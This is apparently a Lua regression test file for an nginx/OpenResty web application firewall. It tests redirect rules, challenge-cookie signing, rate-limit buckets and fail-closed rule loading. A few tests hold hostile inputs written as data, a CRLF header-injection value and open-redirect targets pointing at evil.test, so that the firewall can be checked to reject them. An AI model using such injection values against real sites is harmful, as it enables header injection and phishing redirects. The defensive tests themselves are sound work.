access_scenario("redirect 支持站内路径", {global = {rules = {redirect_rule("/notice")}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/go"
    T.vars.request_uri = "/go"
end, function()
    return ngx.status == 302 and T.resp_headers and T.resp_headers.location == "/notice"
end)

-- rules.json 是磁盘文件，被篡改后可能写入 CR/LF（响应头注入）或协议相对地址。
-- 数据面必须拒绝并退回拦截页，而不是把原值写进 Location。
access_scenario("redirect 目标含 CRLF 时退回 403", {global = {rules = {redirect_rule("https://a.test/\r\nX-Evil: 1")}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/go"
    T.vars.request_uri = "/go"
end, function()
    return ngx.status == 403
end)

access_scenario("redirect 拒绝协议相对地址 //host", {global = {rules = {redirect_rule("//evil.test/x")}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/go"
    T.vars.request_uri = "/go"
end, function()
    return ngx.status == 403
end)

-- observe 模式只记日志：不跳转，也不拦截。
access_scenario("redirect 在 observe 模式不跳转", {
    global = {rules = {}},
    sites = {["1"] = {enabled = true, mode = "observe", rules = {redirect_rule("https://example.com/login")}}},
}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/go"
    T.vars.request_uri = "/go"
end, function()
    return ngx.status == nil
end)

-- 反斜杠会被浏览器规范化为 /：`/\evil.test/x` 等价于 `//evil.test/x`（协议相对地址）。
access_scenario("redirect 拒绝反斜杠形式", {global = {rules = {redirect_rule("/\\evil.test/x")}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/go"
    T.vars.request_uri = "/go"
end, function()
    return ngx.status == 403
end)

-- ==================== 2026-11-28 审查回归：challenge 与 CC ====================

-- 标准 base64 的 '+' '/' 必须能通过 challenge 签名校验。
-- 用固定签名直接验证：旧正则 [%w_%-] 会判为非法，表现为挑战页反复 reload。
do
    reset_state()
    reset_modules()
    local challenge = package.loaded["waf.challenge"]
    T.vars.waf_challenge_secret = "test-secret"
    T.vars.remote_addr = "1.2.3.4"
    T.vars.host = "a.test"
    T.vars.http_user_agent = "ua"
    T.now = 1700000000
    local real_b64 = ngx.encode_base64
    ngx.encode_base64 = function() return "Ab+C/D+/=" end
    T.vars.cookie_waf_challenge = "1700000000.Ab+C/D+/"
    check("challenge 接受含 + / 的标准 base64 签名", challenge.passed() == true)
    ngx.encode_base64 = real_b64
end

-- 规则动作为 challenge 时，已通过挑战的请求不能再下发挑战页，
-- 否则浏览器「命中规则 → 挑战页 → reload → 再命中」无限循环。
do
    reset_state()
    reset_modules()
    write_rules({global = {rules = {{
        id = 1, name = "ch", priority = 10, match_type = "ip", match_value = "1.2.3.4",
        match_op = "exact", action = "challenge", enabled = true}}}})
    T.vars.waf_rules_path = RULES_FILE
    T.vars.waf_site_id = "1"
    T.vars.waf_log_path = "/tmp/waf_test_events.log"
    os.remove("/tmp/waf_test_events.log")
    T.vars.waf_challenge_secret = "test-secret"
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/"
    T.vars.request_uri = "/"
    T.now = T.now + 10
    local challenge = package.loaded["waf.challenge"]
    pcall(function() challenge.respond() end)
    local cookie = T.resp_headers and tostring(T.resp_headers["Set-Cookie"]):match("waf_challenge=([^;]+)")
    -- 清掉签发挑战页留下的状态，模拟「带 cookie 的下一个请求」
    ngx.status = nil
    T.exited = nil
    T.resp_headers = {}
    T.vars.cookie_waf_challenge = cookie
    local access = package.loaded["waf.access"]
    run(function() access.run() end)
    check("challenge 规则通过后不再重复下发挑战页", cookie ~= nil and T.exited == nil and ngx.status == nil)
end

-- 通过挑战的请求使用独立计数桶：不能把同 NAT 出口/IPv6 前缀下
-- 未通过者（普通用户）的配额挤掉。
do
    reset_state()
    reset_modules()
    local cc = require("waf.cc")
    T.vars.remote_addr = "5.6.7.8"
    T.vars.uri = "/"
    T.now = 1000
    local conf = {limit = 3, window = 60, action = "deny"}
    local relaxed_hit = false
    for _ = 1, 3 do
        if cc.check(conf, 10) ~= nil then relaxed_hit = true end
    end
    check("挑战通过者按 10 倍阈值放行", relaxed_hit == false)
    check("挑战通过者不占用普通用户配额", cc.check(conf, 1) == nil)
    check("普通桶第 2 次", cc.check(conf, 1) == nil)
    check("普通桶第 3 次", cc.check(conf, 1) == nil)
    check("普通桶仍按原阈值拦截", cc.check(conf, 1) == "deny")
end

-- ==================== 第二轮复核回归 ====================

-- 层内 log（仅监控）不能吞掉同层的 deny/challenge/redirect。
-- 层间已在 P2-1 修过，这里补层内与 compiled 快表两条路径。
rules_scenario("层内 log 不吞同层 deny", {global = {rules = {
    {id = 1, name = "lg", priority = 5, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true},
    {id = 2, name = "dn", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "dn" end)

rules_scenario("层内 log 不吞同层 challenge", {global = {rules = {
    {id = 1, name = "lg", priority = 1, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true},
    {id = 2, name = "ch", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "challenge", enabled = true},
}}}, base_dims, function(res) return res and res.action == "challenge" and res.rule.name == "ch" end)

rules_scenario("compiled log 不吞慢表 deny", {global = {
    rules = {{id = 2, name = "dn", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}},
    compiled = {ip = {["1.2.3.4"] = {id = 1, name = "fast-log", priority = 1, action = "log"}}},
}}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "dn" end)

rules_scenario("慢表 log 不吞 compiled deny", {global = {
    rules = {{id = 2, name = "lg", priority = 1, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true}},
    compiled = {ip = {["1.2.3.4"] = {id = 1, name = "fast-deny", priority = 10, action = "deny"}}},
}}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "fast-deny" end)

-- load_failure 必须跨 worker 一致：故障状态发布到共享字典后，
-- 未参与文件读取的 worker 也要立刻 fail-closed，而不是静默放行。
do
    reset_state()
    reset_modules()
    local rules = package.loaded["waf.rules"]
    ngx.shared.waf_dict:set("waf:rules:load_failure", "corrupt")
    check("load_failure 跨 worker 从共享字典读取", rules.load_failure() == "corrupt")
    ngx.shared.waf_dict:delete("waf:rules:load_failure")
    check("故障清除后 load_failure 为空", rules.load_failure() == nil)
end

-- 缺少 $waf_challenge_secret 时不能签发永远验不过的 cookie（否则无限 reload）。
do
    reset_state()
    reset_modules()
    local challenge = package.loaded["waf.challenge"]
    T.vars.waf_challenge_secret = ""
    T.vars.remote_addr = "1.2.3.4"
    T.vars.host = "a.test"
    pcall(function() challenge.respond() end)
    check("challenge secret 为空时返回 503 且不签发 cookie",
        T.exited == 503 and (T.resp_headers == nil or T.resp_headers["Set-Cookie"] == nil))
end

-- 降级表满时不能整体清空（那会把攻击者自己的计数归零，等于「填满即重置配额」）。
do
    reset_state()
    reset_modules()
    local cc = package.loaded["waf.cc"]
    ngx.shared.waf_cc_dict = nil
    ngx.shared.waf_dict = nil
    T.now = 1000
    local conf = {limit = 2, window = 60, action = "deny"}
    T.vars.remote_addr = "1.1.1.1"
    cc.check(conf, 1); cc.check(conf, 1); cc.check(conf, 1)
    for i = 1, 2100 do
        T.vars.remote_addr = "10.0." .. math.floor(i / 256) .. "." .. (i % 256)
        cc.check(conf, 1)
    end
    T.vars.remote_addr = "1.1.1.1"
    check("降级表满不清空已有计数", cc.check(conf, 1) == "deny")
end

print(string.format("\n%d passed, %d failed", pass, fail))
os.remove(RULES_FILE)
if fail > 0 then os.exit(1) end
